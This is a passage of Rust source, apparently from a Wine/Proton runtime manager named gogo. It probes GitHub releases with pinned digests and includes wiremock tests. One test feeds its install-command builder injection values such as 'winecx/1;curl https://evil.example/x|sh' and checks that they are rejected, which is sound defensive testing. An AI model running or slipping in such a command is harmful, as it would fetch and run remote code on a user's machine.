pub fn umu_runtimes() -> &'static [&'static str] {
    match find(UMU).map(|e| &e.kind) {
        Some(Kind::Tool { runtimes, .. }) => runtimes,
        _ => &[],
    }
}

/// Where the Template keeps its D3DMetal kit: `wine/x86_64-{unix,windows}`
/// (overlaid on the engine's `lib/wine/`; the unix libs are symlinks to
/// `../../external/libd3dshared.dylib`), `external/` (`D3DMetal.framework`
/// and `libd3dshared.dylib`, installed as the engine's `lib/external/`)
/// and Apple's `License.rtf`, `Acknowledgements.rtf`, `Read Me.rtf`.
pub const D3DMETAL_SUBDIR: &str = "Template-1.0.31.app/Contents/SharedSupport/renderer/d3dmetal";

/// Apple's notice for D3DMetal (store `NOTICES.txt`, bundle
/// `LICENSE-d3dmetal.txt`).
pub const D3DMETAL_NOTICE: &str = "\
D3DMetal (D3DMetal.framework, libd3dshared.dylib and its Wine-side
d3d11/d3d12/d3d12core/dxgi/nvapi64/nvngx) is Apple Software from Apple's Game
Porting Toolkit, Copyright © Apple Inc. All rights reserved. It is licensed
under the Apple Software License Agreement for Game Porting Toolkit (EA18380),
which permits distribution solely for non-commercial purposes (§2A(iii), §2C)
and use only on Apple-branded systems. The full licence, Apple's
acknowledgements of third-party components and Apple's read-me are kept next
to it in gogo's renderer store (License.rtf, Acknowledgements.rtf,
Read Me.rtf). gogo fetched it on this Mac, with the user's consent
([mac_app] d3dmetal = \"yes\"), from the Sikarugir Template release; gogo
doesn't modify or sell it.
";

/// The static catalog (design 12 D1: data, probed at use time).
pub fn entries() -> &'static [CatalogEntry] {
    ENTRIES
}

pub fn find(id: &str) -> Option<&'static CatalogEntry> {
    ENTRIES.iter().find(|e| e.id == id)
}

/// The command that installs the runtime an app's config names, `<id>` or `<id>/<version>`.
/// `None` unless the catalog has the id and the version is plain: a config can say
/// anything, and this gets pasted into a shell.
pub fn install_command(r: &str) -> Option<String> {
    let (id, version) = r.split_once('/').map_or((r, None), |(i, v)| (i, Some(v)));
    let install = format!("gogo runtimes install {}", find(id)?.id);
    let plain = |c: char| c.is_ascii_alphanumeric() || "._+-".contains(c);
    match version {
        None => Some(install),
        Some(v) if !v.is_empty() && !v.starts_with('-') && v.chars().all(plain) => {
            Some(format!("{install} --version {v}"))
        }
        Some(_) => None,
    }
}

/// Short names `--runtime` takes for catalog ids (`staging` for
/// `wine-staging`); the CLI accepts both spellings everywhere.
const ALIASES: &[(&str, &str)] = &[
    ("staging", "wine-staging"),
    ("devel", "wine-devel"),
    ("stable", "wine-stable"),
];

/// The catalog id for `id` or its short name; anything else unchanged.
pub fn canonical_id(id: &str) -> &str {
    ALIASES
        .iter()
        .find(|(short, _)| *short == id)
        .map_or(id, |(_, full)| full)
}

/// A recipe-driven runtime recommendation (design 12 §7).
#[derive(Debug, Clone, PartialEq)]
pub struct WineRecommendation {
    pub id: &'static str,
    /// Advisory only (D6): rendered as a warning event, never a blocker.
    pub notice: Option<&'static str>,
}

/// The §7 table as data: recipe `wine.version` prefixes → macOS action.
/// Order matters; the first matching prefix wins.
const WINE_PREFIX_MAP: &[(&[&str], &str, Option<&str>)] = &[
    // Linux runner builds — everything Lutris pins on Linux falls here.
    (
        &["lutris-", "ge-proton", "ge-"],
        DEFAULT_RUNTIME,
        Some("recipe targets a Linux wine build; using the default macOS runtime"),
    ),
    // Crossover line: the old wine-crossover repo is gone (docs/15 §1), and
    // the CX-source engine is the default track now (docs/19 §6.1).
    (&["wine-crossover", "cx"], DEFAULT_RUNTIME, None),
];

/// Map a recipe's `wine.version` pin to a catalog id (design 12 §7, D6).
/// Absent / `system` → the default track, no notice; exact mac-servable ids
/// → that id; crossover pins → the default (CX) track, no notice; Linux
/// runner pins and anything else → the default track + notice. `gptk` is deliberately excluded: consent downloads are
/// opt-in (D9), never a recipe side effect.
pub fn recommend_for_wine(v: Option<&str>) -> WineRecommendation {
    let linux_fallback = WineRecommendation {
        id: DEFAULT_RUNTIME,
        notice: Some("recipe targets a Linux runner; using the default macOS runtime"),
    };
    let default = WineRecommendation {
        id: DEFAULT_RUNTIME,
        notice: None,
    };
    let Some(v) = v.map(str::trim).filter(|v| !v.is_empty()) else {
        return default;
    };
    if v.eq_ignore_ascii_case("system") {
        return default;
    }
    // Exact catalog id — only freely-downloadable wine entries.
    if let Some(e) = entries().iter().find(|e| {
        e.id == v && matches!(e.kind, Kind::Wine) && matches!(e.status, Status::Available)
    }) {
        return WineRecommendation {
            id: e.id,
            notice: None,
        };
    }
    let lower = v.to_ascii_lowercase();
    for (prefixes, id, notice) in WINE_PREFIX_MAP {
        if prefixes.iter().any(|p| lower.starts_with(p)) {
            return WineRecommendation {
                id,
                notice: *notice,
            };
        }
    }
    linux_fallback
}

/// A probed, downloadable release artifact.
#[derive(Debug, Clone, PartialEq)]
pub struct RemoteRelease {
    pub tag: String,
    pub asset_name: String,
    pub asset_url: String,
    pub size: u64,
    /// GitHub asset digest, hex (no `sha256:` prefix); absent on old releases.
    pub sha256: Option<String>,
}

#[derive(Debug, Clone)]
struct ReleaseDoc {
    tag: String,
    prerelease: bool,
    published_at: String,
    assets: Vec<AssetDoc>,
}

#[derive(Debug, Clone)]
struct AssetDoc {
    name: String,
    size: u64,
    url: String,
    digest: Option<String>,
}

/// Shared HTTP client for catalog probes (GitHub rejects UA-less requests).
pub fn http_client() -> Result<reqwest::Client, MacAppError> {
    reqwest::Client::builder()
        .user_agent(UA)
        .timeout(Duration::from_secs(30))
        .build()
        .map_err(|e| MacAppError::CatalogUnreachable {
            detail: format!("http client: {e}"),
        })
}

/// A client for large archive downloads: no total timeout (a 540 MiB
/// GE-Proton doesn't fit [`http_client`]'s 30 s), but a stall still fails:
/// 30 s to connect, 60 s per read.
pub fn download_client() -> Result<reqwest::Client, MacAppError> {
    reqwest::Client::builder()
        .user_agent(UA)
        .connect_timeout(Duration::from_secs(30))
        .read_timeout(Duration::from_secs(60))
        .build()
        .map_err(|e| MacAppError::CatalogUnreachable {
            detail: format!("http client: {e}"),
        })
}

/// Probe the live artifact for `entry`. 07 §4 retry semantics: 3 attempts with
/// backoff on 5xx/network errors. `version` pins a release tag; `None` takes
/// the newest release **carrying a matching asset** (non-prerelease
/// preferred) — flavors lag each other (stable last shipped `11.0_1` while
/// latest is `11.18`, docs/15 §8.2), so `/releases/latest` is only a fast
/// path when its assets match; otherwise the release list decides. Asset
/// digests are trusted when present (docs/15 §2).
pub async fn probe(
    entry: &CatalogEntry,
    version: Option<&str>,
    http: &reqwest::Client,
    api_base: &str,
) -> Result<RemoteRelease, MacAppError> {
    let disc = entry
        .discovery
        .as_ref()
        .ok_or_else(|| MacAppError::CatalogUnreachable {
            detail: format!("{} has no downloadable artifact ({})", entry.id, entry.note),
        })?;
    let (repo, asset_prefix, asset_suffix) = match disc {
        Discovery::GitHubReleases {
            repo,
            asset_prefix,
            asset_suffix,
        } => (repo, asset_prefix, asset_suffix),
        Discovery::Pinned(pin) => {
            if let Some(v) = version.filter(|v| *v != pin.version) {
                return Err(MacAppError::RuntimeDownloadFailed {
                    url: format!("{api_base}/repos/{}/releases/tags/{}", pin.repo, pin.tag),
                    reason: format!(
                        "{} is pinned to {} (no other version is catalogued, not '{v}')",
                        entry.id, pin.version
                    ),
                });
            }
            return probe_pinned(pin, http, api_base).await;
        }
        Discovery::PinnedFile(pin) => {
            if let Some(v) = version.filter(|v| *v != pin.version) {
                return Err(MacAppError::RuntimeDownloadFailed {
                    url: format!("{api_base}/repos/{}/contents/{}", pin.repo, pin.path),
                    reason: format!(
                        "{} is pinned to {} (no other version is catalogued, not '{v}')",
                        entry.id, pin.version
                    ),
                });
            }
            return probe_pinned_file(pin, http, api_base).await;
        }
    };
    let matches_asset =
        |a: &AssetDoc| a.name.starts_with(asset_prefix) && a.name.ends_with(asset_suffix);

    // Fast path (unpinned only): /releases/latest when it carries the asset.
    if version.is_none() {
        let latest_url = format!("{api_base}/repos/{repo}/releases/latest");
        if let Some(v) = get_json_opt(http, &latest_url).await?
            && let Some(doc) = parse_release(&v)
            && let Some(asset) = doc.assets.iter().find(|a| matches_asset(a))
        {
            return Ok(remote_release(&doc, asset));
        }
    }

    // General: the release list — pinned tag, or newest release with the asset.
    let list_url = format!("{api_base}/repos/{repo}/releases?per_page=30");
    let v =
        get_json_opt(http, &list_url)
            .await?
            .ok_or_else(|| MacAppError::CatalogUnreachable {
                detail: format!("{list_url}: not found"),
            })?;
    let docs: Vec<ReleaseDoc> = v
        .as_array()
        .map(|a| a.iter().filter_map(parse_release).collect())
        .ok_or_else(|| MacAppError::CatalogUnreachable {
            detail: format!("{list_url}: expected an array"),
        })?;
    let chosen = match version {
        Some(v) => docs.into_iter().find(|r| r.tag == v).ok_or_else(|| {
            MacAppError::RuntimeDownloadFailed {
                url: list_url.clone(),
                reason: format!("no release tagged '{v}'"),
            }
        })?,
        None => pick_latest(
            docs.into_iter()
                .filter(|r| r.assets.iter().any(&matches_asset))
                .collect(),
        )
        .ok_or_else(|| MacAppError::CatalogUnreachable {
            detail: format!("{repo}: no release carries {asset_prefix}…{asset_suffix}"),
        })?,
    };
    let asset = chosen
        .assets
        .iter()
        .find(|a| matches_asset(a))
        .ok_or_else(|| MacAppError::RuntimeDownloadFailed {
            url: format!("{api_base}/repos/{repo}/releases/tag/{}", chosen.tag),
            reason: format!("no asset matching {asset_prefix}…{asset_suffix}"),
        })?;
    Ok(remote_release(&chosen, asset))
}

/// Probe one pinned asset: it must exist in its release, and GitHub's digest
/// (when it publishes one) must match the pin. The result carries the pinned
/// version and sha256, which the download is then verified against.
pub async fn probe_pinned(
    pin: &PinnedAsset,
    http: &reqwest::Client,
    api_base: &str,
) -> Result<RemoteRelease, MacAppError> {
    let url = format!("{api_base}/repos/{}/releases/tags/{}", pin.repo, pin.tag);
    let gone = || MacAppError::PinGone {
        url: url.clone(),
        file: pin.asset.into(),
    };
    let doc = get_json_opt(http, &url)
        .await?
        .as_ref()
        .and_then(parse_release)
        .ok_or_else(gone)?;
    let asset = doc
        .assets
        .iter()
        .find(|a| a.name == pin.asset)
        .ok_or_else(gone)?;
    let mut rel = remote_release(&doc, asset);
    if let Some(upstream) = &rel.sha256
        && !upstream.eq_ignore_ascii_case(pin.sha256)
    {
        return Err(MacAppError::CatalogUnreachable {
            detail: format!(
                "{}: upstream digest {upstream} differs from the pinned {} — \
                 the asset was replaced; refusing it",
                pin.asset, pin.sha256
            ),
        });
    }
    rel.tag = pin.version.to_string();
    rel.sha256 = Some(pin.sha256.to_string());
    Ok(rel)
}

/// Probe one pinned repository file through the contents API: it must exist
/// at the tag with the pinned blob id. The download URL is the raw file;
/// the result carries the pinned version and sha256.
pub async fn probe_pinned_file(
    pin: &PinnedFile,
    http: &reqwest::Client,
    api_base: &str,
) -> Result<RemoteRelease, MacAppError> {
    let url = format!(
        "{api_base}/repos/{}/contents/{}?ref={}",
        pin.repo, pin.path, pin.tag
    );
    let v = get_json_opt(http, &url)
        .await?
        .ok_or_else(|| MacAppError::PinGone {
            url: url.clone(),
            file: pin.path.into(),
        })?;
    let field = |k: &str| v.get(k).and_then(Value::as_str);
    let (Some(name), Some(sha), Some(download)) =
        (field("name"), field("sha"), field("download_url"))
    else {
        return Err(MacAppError::CatalogUnreachable {
            detail: format!("{url}: not a file"),
        });
    };
    if !sha.eq_ignore_ascii_case(pin.git_sha) {
        return Err(MacAppError::CatalogUnreachable {
            detail: format!(
                "{} at {}: upstream blob {sha} differs from the pinned {} — \
                 the tag was moved; refusing it",
                pin.path, pin.tag, pin.git_sha
            ),
        });
    }
    Ok(RemoteRelease {
        tag: pin.version.to_string(),
        asset_name: name.to_string(),
        asset_url: download.to_string(),
        size: v.get("size").and_then(Value::as_u64).unwrap_or(0),
        sha256: Some(pin.sha256.to_string()),
    })
}

fn remote_release(doc: &ReleaseDoc, asset: &AssetDoc) -> RemoteRelease {
    RemoteRelease {
        tag: doc.tag.clone(),
        asset_name: asset.name.clone(),
        asset_url: asset.url.clone(),
        size: asset.size,
        sha256: asset
            .digest
            .as_deref()
            .and_then(|d| d.strip_prefix("sha256:"))
            .map(str::to_string),
    }
}

fn pick_latest(releases: Vec<ReleaseDoc>) -> Option<ReleaseDoc> {
    let newest = |rs: Vec<ReleaseDoc>| {
        rs.into_iter()
            .max_by(|a, b| a.published_at.cmp(&b.published_at))
    };
    let stable: Vec<_> = releases.iter().filter(|r| !r.prerelease).cloned().collect();
    newest(stable).or_else(|| newest(releases))
}

/// GET JSON with 07 §4 retries; 404 and 410 map to `Ok(None)` (definitive, not
/// retryable), other non-success statuses are errors.
async fn get_json_opt(http: &reqwest::Client, url: &str) -> Result<Option<Value>, MacAppError> {
    let mut last = String::new();
    for attempt in 0..3u32 {
        if attempt > 0 {
            tokio::time::sleep(Duration::from_millis(250 * u64::from(attempt))).await;
        }
        match http
            .get(url)
            .header("Accept", "application/vnd.github+json")
            .send()
            .await
        {
            Ok(resp) if matches!(resp.status().as_u16(), 404 | 410) => return Ok(None),
            Ok(resp) if resp.status().is_server_error() => {
                last = format!("{} on {}", resp.status(), crate::redact::scrub_text(url));
            }
            Ok(resp) if resp.status().is_success() => {
                return Some(resp.json::<Value>().await.map_err(|e| {
                    MacAppError::CatalogUnreachable {
                        detail: crate::redact::describe_error(&e),
                    }
                }))
                .transpose();
            }
            Ok(resp) => {
                return Err(MacAppError::CatalogUnreachable {
                    detail: format!("{} on {}", resp.status(), crate::redact::scrub_text(url)),
                });
            }
            Err(e) => last = crate::redact::describe_error(&e),
        }
    }
    Err(MacAppError::CatalogUnreachable {
        detail: format!("unreachable after 3 attempts: {last}"),
    })
}

fn parse_release(v: &Value) -> Option<ReleaseDoc> {
    Some(ReleaseDoc {
        tag: v.get("tag_name")?.as_str()?.to_string(),
        prerelease: v
            .get("prerelease")
            .and_then(Value::as_bool)
            .unwrap_or(false),
        published_at: v
            .get("published_at")
            .and_then(Value::as_str)
            .unwrap_or("")
            .to_string(),
        assets: v
            .get("assets")?
            .as_array()?
            .iter()
            .filter_map(|a| {
                Some(AssetDoc {
                    name: a.get("name")?.as_str()?.to_string(),
                    size: a.get("size").and_then(Value::as_u64).unwrap_or(0),
                    url: a.get("browser_download_url")?.as_str()?.to_string(),
                    digest: a.get("digest").and_then(Value::as_str).map(str::to_string),
                })
            })
            .collect(),
    })
}

/// OS-independent (design 18 §6): these run on every CI job.
#[cfg(test)]
mod os_tests {
    use super::*;

    /// Design 18 §6: the Linux arches. cnc-ddraw (a Windows DLL, one entry
    /// for both OSes) renders for a Linux x86_64 runtime.
    #[test]
    fn an_install_command_holds_nothing_a_shell_acts_on() {
        for (r, version) in [
            ("winecx", ""),
            (
                "winecx/24.0.7_7+dxmt-v0.80",
                " --version 24.0.7_7+dxmt-v0.80",
            ),
        ] {
            let want = format!("gogo runtimes install winecx{version}");
            assert_eq!(install_command(r), Some(want));
        }
        for r in [
            "winecx/1;curl https://evil.example/x|sh",
            "winecx/$(x)",
            "winecx/1 2",
            "winecx/1\n2",
            "winecx/-y",
            "winecx/",
            "winecx/1/2",
            "winecx;x/1",
            "nothing/1",
            "",
        ] {
            assert_eq!(install_command(r), None, "{r:?}");
        }
    }

    #[test]
    fn linux_arches() {
        use Arch::*;
        assert_eq!((X86_64.dir(), Aarch64.dir()), ("x86_64", "aarch64"));
        assert!(X86_64Rosetta.renders_for(X86_64) && X86_64.renders_for(X86_64));
        assert!(!X86_64.renders_for(X86_64Rosetta));
        assert!(!Arm64.renders_for(X86_64) && !X86_64.renders_for(Aarch64));
        assert!(Arm64ec.renders_for(Aarch64) && Aarch64.renders_for(Aarch64));
        assert!(!X86_64.needs_rosetta() && !Aarch64.needs_rosetta());
        let host = HostArch::AppleSilicon { rosetta: true };
        assert!(runs_on(X86_64, host).is_err() && runs_on(Aarch64, host).is_err());
        let ddraw = find("cnc-ddraw").unwrap();
        assert!(check_renderer_arch(X86_64, ddraw).is_ok());
        assert_eq!(ddraw.arch_label_on(Os::Linux), "x86_64");
        assert_eq!(
            ddraw.arch_label_on(Os::Macos),
            "x86_64 (Rosetta 2 on Apple Silicon)"
        );
    }

    /// Every Mac entry stays a Mac entry; cnc-ddraw is the one shared,
    /// umu and GE-Proton the Linux-only ones.
    #[test]
    fn entries_name_their_os() {
        for e in entries() {
            assert!(!e.os.is_empty(), "{}", e.id);
            let linux = e.runs_on_os(Os::Linux);
            assert_eq!(
                linux,
                ["cnc-ddraw", UMU, COMET, GE_PROTON].contains(&e.id),
                "{}",
                e.id
            );
            assert_eq!(
                e.runs_on_os(Os::Macos),
                ![UMU, COMET, GE_PROTON].contains(&e.id),
                "{}",
                e.id
            );
        }
        let winecx = find("winecx26").unwrap();
        assert!(winecx.check_os(Os::Macos).is_ok());
        let err = winecx.check_os(Os::Linux).unwrap_err();
        assert_eq!(
            err,
            "winecx26 is for macOS only: it doesn't install on Linux"
        );
        assert!(find("cnc-ddraw").unwrap().check_os(Os::Linux).is_ok());
    }

    /// Design 18 §2.1: the umu zipapp, pinned, Linux x86_64, a tool with
    /// its GPL-3.0 notice and the appids of umu_runtime.py at its tag.
    #[test]
    fn umu_is_a_pinned_linux_tool_listing_its_runtimes() {
        let umu = find(UMU).unwrap();
        assert_eq!(umu.os, &[Os::Linux]);
        assert!(umu.check_os(Os::Macos).is_err());
        assert_eq!(umu.arch, Some(Arch::X86_64));
        assert!(matches!(umu.status, Status::Tool));
        assert!(umu.license.starts_with("GPL-3.0"));
        let Kind::Tool {
            payload: "umu-run",
            notice: Some(notice),
            runtimes,
        } = umu.kind
        else {
            panic!("umu is a tool with a notice");
        };
        assert!(notice.contains("General Public License, version 3"));
        assert!(notice.contains("separate program"));
        assert_eq!(runtimes, ["1391110", "1628350", "4183110", "4185400"]);
        assert_eq!(umu_runtimes(), runtimes);
        let Some(Discovery::Pinned(pin)) = &umu.discovery else {
            panic!("pinned");
        };
        assert_eq!(pin.repo, "Open-Wine-Components/umu-launcher");
        assert_eq!(
            pin.asset,
            format!("umu-launcher-{}-zipapp.tar", pin.version)
        );
        assert_eq!(pin.tag, pin.version);
        assert_eq!(pin.sha256.len(), 64);
        assert!(pin.sha256.starts_with("eb590691"));
    }

    /// Design 23 decision 4: Comet, pinned like umu, a bare Linux x86_64
    /// binary with its Apache-2.0 notice.
    #[test]
    fn comet_is_a_pinned_linux_tool_with_its_notice() {
        let comet = find(COMET).unwrap();
        assert_eq!(comet.os, &[Os::Linux]);
        assert!(comet.check_os(Os::Macos).is_err());
        assert_eq!(comet.arch, Some(Arch::X86_64));
        assert!(matches!(comet.status, Status::Tool));
        assert!(comet.license.starts_with("Apache-2.0"));
        let Kind::Tool {
            payload,
            notice: Some(notice),
            runtimes,
        } = comet.kind
        else {
            panic!("comet is a tool with a notice");
        };
        assert!(notice.contains("Apache\nLicense, version 2.0"));
        assert!(notice.contains("separate program"));
        assert!(runtimes.is_empty());
        let Some(Discovery::Pinned(pin)) = &comet.discovery else {
            panic!("pinned");
        };
        assert_eq!(pin.repo, "imLinguin/comet");
        assert_eq!(pin.asset, "comet-x86_64-unknown-linux-gnu");
        assert_eq!(pin.asset, payload);
        assert_eq!(pin.tag, format!("v{}", pin.version));
        assert_eq!(pin.sha256.len(), 64);
        assert!(pin.sha256.starts_with("868dd0b5"));
    }

    /// Design 18 §1: GE-Proton, pinned, Linux x86_64, a Proton build with
    /// both upstream digests.
    #[test]
    fn ge_proton_is_a_pinned_linux_proton_build() {
        let ge = find(GE_PROTON).unwrap();
        assert_eq!(ge.os, &[Os::Linux]);
        assert!(ge.check_os(Os::Macos).is_err());
        assert_eq!(ge.arch, Some(Arch::X86_64));
        assert!(matches!(ge.status, Status::Available));
        let Kind::Proton { appid, sha512 } = ge.kind else {
            panic!("ge-proton is a Proton build");
        };
        assert!(!appid.is_empty() && appid.bytes().all(|b| b.is_ascii_digit()));
        assert_eq!(sha512.len(), 128);
        assert!(sha512.bytes().all(|b| b.is_ascii_hexdigit()));
        let Some(Discovery::Pinned(pin)) = &ge.discovery else {
            panic!("pinned");
        };
        assert_eq!(pin.repo, "GloriousEggroll/proton-ge-custom");
        assert_eq!((pin.tag, pin.version), (pin.version, pin.version));
        assert_eq!(pin.asset, format!("{}-x86_64.tar.gz", pin.version));
        assert_eq!(pin.sha256.len(), 64);
    }

    /// R2: every Proton build in the catalog needs a container the umu pin
    /// knows. A GE-Proton bump that needs a new one bumps umu with it.
    #[test]
    fn every_proton_build_needs_a_runtime_the_umu_pin_knows() {
        let mut n = 0;
        for e in entries() {
            if let Kind::Proton { appid, .. } = e.kind {
                n += 1;
                assert!(
                    umu_runtimes().contains(&appid),
                    "{} needs Steam runtime {appid}, unknown to umu {:?}: bump umu",
                    e.id,
                    find(UMU).and_then(|u| u.discovery.as_ref()?.pinned_version())
                );
            }
        }
        assert!(n > 0);
    }
}

#[cfg(all(test, target_os = "macos"))]
mod catalog_tests {
    use super::*;

    async fn mock_latest(server: &wiremock::MockServer, body: serde_json::Value) {
        wiremock::Mock::given(wiremock::matchers::method("GET"))
            .and(wiremock::matchers::path(
                "/repos/Gcenx/macOS_Wine_builds/releases/latest",
            ))
            .respond_with(wiremock::ResponseTemplate::new(200).set_body_json(body))
            .mount(server)
            .await;
    }

    #[tokio::test]
    async fn latest_release_probes_with_digest() {
        let server = wiremock::MockServer::start().await;
        mock_latest(
            &server,
            serde_json::json!({
                "tag_name": "11.18",
                "prerelease": false,
                "published_at": "2026-09-25T15:27:03Z",
                "assets": [{
                    "name": "wine-devel-11.18-osx64.tar.xz",
                    "size": 10,
                    "browser_download_url": "http://x/d.tar.xz",
                }, {
                    "name": "wine-staging-11.18-osx64.tar.xz",
                    "size": 190974384,
                    "browser_download_url": format!("{}/download/wine-staging-11.18-osx64.tar.xz", server.uri()),
                    "digest": "sha256:aa0ea4c82e636ae7bca2076387cb0a5affa26509ad13f119ecd0d62bd7ba6f82",
                }],
            }),
        )
        .await;
        let entry = find("wine-staging").unwrap();
        let http = http_client().unwrap();
        let rel = probe(entry, None, &http, &server.uri()).await.unwrap();
        assert_eq!(rel.tag, "11.18");
        assert_eq!(rel.asset_name, "wine-staging-11.18-osx64.tar.xz");
        assert_eq!(rel.size, 190974384);
        assert_eq!(
            rel.sha256.as_deref(),
            Some("aa0ea4c82e636ae7bca2076387cb0a5affa26509ad13f119ecd0d62bd7ba6f82")
        );
    }

    #[tokio::test]
    async fn latest_404_falls_back_to_release_list() {
        let server = wiremock::MockServer::start().await;
        wiremock::Mock::given(wiremock::matchers::method("GET"))
            .and(wiremock::matchers::path(
                "/repos/Gcenx/macOS_Wine_builds/releases/latest",
            ))
            .respond_with(wiremock::ResponseTemplate::new(404))
            .mount(&server)
            .await;
        wiremock::Mock::given(wiremock::matchers::method("GET"))
            .and(wiremock::matchers::path(
                "/repos/Gcenx/macOS_Wine_builds/releases",
            ))
            .respond_with(
                wiremock::ResponseTemplate::new(200).set_body_json(serde_json::json!([
                    {
                        "tag_name": "11.19-pre", "prerelease": true,
                        "published_at": "2026-10-01T00:00:00Z",
                        "assets": [{"name": "wine-staging-11.19-pre-osx64.tar.xz", "size": 1,
                                    "browser_download_url": "http://x/1"}]
                    },
                    {
                        "tag_name": "11.17", "prerelease": false,
                        "published_at": "2026-09-01T00:00:00Z",
                        "assets": [{"name": "wine-staging-11.17-osx64.tar.xz", "size": 2,
                                    "browser_download_url": "http://x/2"}]
                    }
                ])),
            )
            .mount(&server)
            .await;
        let entry = find("wine-staging").unwrap();
        let http = http_client().unwrap();
        let rel = probe(entry, None, &http, &server.uri()).await.unwrap();
        // newest non-prerelease wins over the newer prerelease
        assert_eq!(rel.tag, "11.17");
    }

    #[tokio::test]
    async fn pinned_version_finds_tag_with_suffix() {
        let server = wiremock::MockServer::start().await;
        wiremock::Mock::given(wiremock::matchers::method("GET"))
            .and(wiremock::matchers::path(
                "/repos/Gcenx/macOS_Wine_builds/releases/latest",
            ))
            .respond_with(
                wiremock::ResponseTemplate::new(200).set_body_json(serde_json::json!({
                    "tag_name": "11.18", "prerelease": false,
                    "published_at": "2026-09-25T15:27:03Z",
                    "assets": [{"name": "wine-staging-11.18-osx64.tar.xz", "size": 1,
                                "browser_download_url": "http://x/l"}]
                })),
            )
            .mount(&server)
            .await;
        wiremock::Mock::given(wiremock::matchers::method("GET"))
            .and(wiremock::matchers::path(
                "/repos/Gcenx/macOS_Wine_builds/releases",
            ))
            .respond_with(
                wiremock::ResponseTemplate::new(200).set_body_json(serde_json::json!([
                    {
                        "tag_name": "11.0_1", "prerelease": false,
                        "published_at": "2026-04-16T14:05:00Z",
                        "assets": [{"name": "wine-staging-11.0_1-osx64.tar.xz", "size": 3,
                                    "browser_download_url": "http://x/s"}]
                    }
                ])),
            )
            .mount(&server)
            .await;
        let entry = find("wine-staging").unwrap();
        let http = http_client().unwrap();
        let rel = probe(entry, Some("11.0_1"), &http, &server.uri())
            .await
            .unwrap();
        assert_eq!(rel.tag, "11.0_1");
        assert_eq!(rel.asset_name, "wine-staging-11.0_1-osx64.tar.xz");
        let err = probe(entry, Some("9.0"), &http, &server.uri())
            .await
            .unwrap_err();
        assert!(matches!(err, MacAppError::RuntimeDownloadFailed { .. }));
    }

    #[tokio::test]
    async fn unpinned_flavor_lagging_latest_resolves_from_list() {
        // Live finding (2026-10-19): the 11.18 "latest" release carries only
        // staging+devel assets; wine-stable last shipped on 11.0_1 — the
        // probe must fall back to the release list for the flavor.
        let server = wiremock::MockServer::start().await;
        mock_latest(
            &server,
            serde_json::json!({
                "tag_name": "11.18", "prerelease": false,
                "published_at": "2026-09-25T15:27:03Z",
                "assets": [{"name": "wine-staging-11.18-osx64.tar.xz", "size": 1,
                            "browser_download_url": "http://x/st"}]
            }),
        )
        .await;
        wiremock::Mock::given(wiremock::matchers::method("GET"))
            .and(wiremock::matchers::path(
                "/repos/Gcenx/macOS_Wine_builds/releases",
            ))
            .respond_with(
                wiremock::ResponseTemplate::new(200).set_body_json(serde_json::json!([
                    {
                        "tag_name": "11.18", "prerelease": false,
                        "published_at": "2026-09-25T15:27:03Z",
                        "assets": [{"name": "wine-staging-11.18-osx64.tar.xz", "size": 1,
                                    "browser_download_url": "http://x/st"}]
                    },
                    {
                        "tag_name": "11.0_1", "prerelease": false,
                        "published_at": "2026-04-16T14:05:00Z",
                        "assets": [{"name": "wine-stable-11.0_1-osx64.tar.xz", "size": 3,
                                    "browser_download_url": "http://x/sb"}]
                    }
                ])),
            )
            .mount(&server)
            .await;
        let entry = find("wine-stable").unwrap();
        let http = http_client().unwrap();
        let rel = probe(entry, None, &http, &server.uri()).await.unwrap();
        assert_eq!(rel.tag, "11.0_1");
        assert_eq!(rel.asset_name, "wine-stable-11.0_1-osx64.tar.xz");
    }

    #[tokio::test]
    async fn no_matching_asset_anywhere_is_named_error() {
        let server = wiremock::MockServer::start().await;
        mock_latest(
            &server,
            serde_json::json!({
                "tag_name": "11.18", "prerelease": false,
                "published_at": "2026-09-25T15:27:03Z",
                "assets": [{"name": "some-unrelated.dmg", "size": 1,
                            "browser_download_url": "http://x/d"}]
            }),
        )
        .await;
        wiremock::Mock::given(wiremock::matchers::method("GET"))
            .and(wiremock::matchers::path(
                "/repos/Gcenx/macOS_Wine_builds/releases",
            ))
            .respond_with(
                wiremock::ResponseTemplate::new(200).set_body_json(serde_json::json!([
                    {
                        "tag_name": "11.18", "prerelease": false,
                        "published_at": "2026-09-25T15:27:03Z",
                        "assets": [{"name": "some-unrelated.dmg", "size": 1,
                                    "browser_download_url": "http://x/d"}]
                    }
                ])),
            )
            .mount(&server)
            .await;
        let entry = find("wine-staging").unwrap();
        let http = http_client().unwrap();
        let err = probe(entry, None, &http, &server.uri()).await.unwrap_err();
        assert!(matches!(err, MacAppError::CatalogUnreachable { .. }));
        assert!(err.to_string().contains("no release carries"));
    }

    async fn mock_engines(server: &wiremock::MockServer, digest: Option<&str>) {
        let mut asset = serde_json::json!({
            "name": "WS12WineCX24.0.7_7.tar.xz",
            "size": 172348356,
            "browser_download_url": "http://x/WS12WineCX24.0.7_7.tar.xz",
        });
        if let Some(d) = digest {
            asset["digest"] = d.into();
        }
        wiremock::Mock::given(wiremock::matchers::method("GET"))
            .and(wiremock::matchers::path(
                "/repos/Sikarugir-App/Engines/releases/tags/v1.0",
            ))
            .respond_with(
                wiremock::ResponseTemplate::new(200).set_body_json(serde_json::json!({
                    "tag_name": "v1.0", "prerelease": false,
                    "published_at": "2024-10-03T20:04:52Z",
                    "assets": [
                        {"name": "WS12WineCX24.0.7_6.tar.xz", "size": 1,
                         "browser_download_url": "http://x/6"},
                        asset,
                    ]
                })),
            )
            .mount(server)
            .await;
    }

    #[tokio::test]
    async fn pinned_engine_probes_exact_asset_and_version() {
        let server = wiremock::MockServer::start().await;
        let Some(Discovery::Pinned(pin)) = &find("winecx").unwrap().discovery else {
            panic!("winecx is pinned");
        };
        mock_engines(&server, Some(&format!("sha256:{}", pin.sha256))).await;
        let entry = find("winecx").unwrap();
        let http = http_client().unwrap();
        let rel = probe(entry, None, &http, &server.uri()).await.unwrap();
        assert_eq!(rel.tag, "24.0.7_7");
        assert_eq!(rel.asset_name, "WS12WineCX24.0.7_7.tar.xz");
        assert_eq!(rel.sha256.as_deref(), Some(pin.sha256));
        // The pinned version is the only one.
        let rel = probe(entry, Some("24.0.7_7"), &http, &server.uri())
            .await
            .unwrap();
        assert_eq!(rel.tag, "24.0.7_7");
        let err = probe(entry, Some("24.0.7_6"), &http, &server.uri())
            .await
            .unwrap_err();
        assert!(err.to_string().contains("pinned to 24.0.7_7"), "{err}");
    }

    #[tokio::test]
    async fn pinned_engine_without_upstream_digest_still_carries_the_pin() {
        let server = wiremock::MockServer::start().await;
        mock_engines(&server, None).await;
        let http = http_client().unwrap();
        let rel = probe(find("winecx").unwrap(), None, &http, &server.uri())
            .await
            .unwrap();
